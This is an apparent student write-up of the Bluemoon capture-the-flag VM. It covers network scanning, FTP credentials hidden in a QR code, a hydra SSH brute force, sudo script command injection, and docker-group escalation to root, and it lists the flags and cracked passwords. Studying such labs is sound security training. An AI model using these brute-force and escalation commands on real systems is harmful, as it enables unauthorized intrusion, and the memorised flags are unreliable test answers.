# Vulnerability Analysis (Bluemoon)

**Name:** Ainsya Batrisya Binti Abdullah
**Matric No:** 52215125921

---

## 1. Setup

- Download the `bluemoon.ova` in UTM VirtualBox.
- Run Kali Linux and Bluemoon at the same time, under the same network.

---

## 2. Find Our Own IP Address

```bash
ifconfig
```

![ifconfig output](images/01-ifconfig.png)

---

## 3. Scan the Network for Bluemoon

```bash
nmap -sn 172.20.10.0/24
```

![nmap scan result](images/02-nmap-scan.png)

This scans the subnet to discover other live hosts, including the Bluemoon target machine.

---

## 4. Browse to Bluemoon's IP

Open a browser and navigate to the discovered IP address (`http://172.20.10.6`).

![Bluemoon welcome page](images/03-browser-welcome.png)

---

## 5. Directory Enumeration

```bash
gobuster dir -u http://172.20.10.6 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

![gobuster scan result](images/04-gobuster-scan.png)

Navigating to `/hidden_text` shows a "Maintenance" page, but a QR code image (`QR_C0d3.png`) is found within the directory.

![hidden_text maintenance page](images/05-hidden-text-maintenance.png)

---

## 6. Decode the QR Code

![QR code found](images/06-qr-code.png)

Upload the QR code image to [https://zxing.org/w/decode.jspx](https://zxing.org/w/decode.jspx) to extract the embedded script.

![zxing decode result](images/07-zxing-decode.png)

**Decoded script:**

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

This reveals FTP credentials:
- **Username:** `userftp`
- **Password:** `ftp@ssword`

---

## 7. Login via FTP

```bash
ftp 172.20.10.6
```

![ftp login](images/08-ftp-login.png)

---

## 8. List and Download Files

```bash
ls
```

![ftp directory listing](images/09-ftp-ls.png)

**Files found:**
```
information.txt
p_lists.txt
```

Both files are downloaded via FTP (`get information.txt`, `get p_lists.txt`).

![ftp file download](images/10-ftp-get-files.png)

---

## 9. View File Contents

```bash
cat information.txt
```

![cat information.txt](images/11-cat-information-txt.png)

```bash
cat p_lists.txt
```

![cat p_lists.txt](images/12-cat-p-lists-txt.png)

**p_lists.txt** — a wordlist of candidate passwords for user `robin`.

---

## 10. Brute-Force SSH Credentials

```bash
hydra -l robin -P p_lists.txt ssh://172.20.10.6
```

![hydra crack result](images/13-hydra-crack.png)

✅ **Password for `robin`:** `k4rv3ndh4nh4ck3r`

---

## 11. SSH Login as Robin

```bash
ssh robin@172.20.10.6
```

![ssh login as robin](images/14-ssh-login-robin.png)

List files and read the first flag:

```bash
ls -al
cat user1.txt
```

![user1 flag](images/15-user1-flag.png)

**🚩 User-1 Flag:**
```
Flag{uSer1r34ch3d5ucc355fully}
```

---

## 12. Check Sudo Privileges

```bash
sudo -l
cat feedback.sh
```

![sudo -l and feedback.sh script](images/16-sudo-l-feedback-script.png)

```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

The script reads a `$feedback` variable and executes it directly — a command injection vulnerability.

---

## 13. Privilege Escalation to User Jerry

```bash
sudo -u jerry /home/robin/project/feedback.sh
```

- **Name:** `jerry`
- **Feedback:** `/bin/bash` (exploits the command injection to spawn a shell as `jerry`)

![feedback.sh exploit and user2 flag](images/17-feedback-exploit-jerry-user2-flag.png)

**🚩 User-2 Flag:**
```
Flag{Y0ur34ch3du53r25uc355fully}
```

Message found:
```
You Are Reached Near To Me ... Try To Find
- Root
```

---

## 14. Upgrade to an Interactive Shell

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
id
```

![python pty spawn and id](images/18-python-pty-spawn-id.png)

```
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

Jerry is part of the **docker** group — a privilege escalation vector.

---

## 15. Exploit Docker Group for Root Access

```bash
docker image ls
```

![docker image ls](images/19-docker-image-ls.png)

Mount the host filesystem into a privileged container:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
cat /root/root.txt
```

![docker chroot root access and root flag](images/20-docker-chroot-root-flag.png)

**🚩 Root Flag:**
```
Flag{r00t-H4ckTh3P14n3t0nc34g41n}
```

---

## Summary

| Stage | Technique | Result |
|---|---|---|
| Recon | `nmap`, `gobuster` | Found hidden directory + QR code |
| Initial Access | QR decode → FTP creds | Retrieved password list |
| Credential Access | `hydra` SSH brute-force | Cracked `robin`'s password |
| User-1 Flag | SSH login | `Flag{uSer1r34ch3d5ucc355fully}` |
| Privilege Escalation 1 | `sudo` script command injection | Shell as `jerry` |
| User-2 Flag | File read | `Flag{Y0ur34ch3du53r25uc355fully}` |
| Privilege Escalation 2 | Docker group → container mount | Root shell |
| Root Flag | File read | `Flag{r00t-H4ckTh3P14n3t0nc34g41n}` |
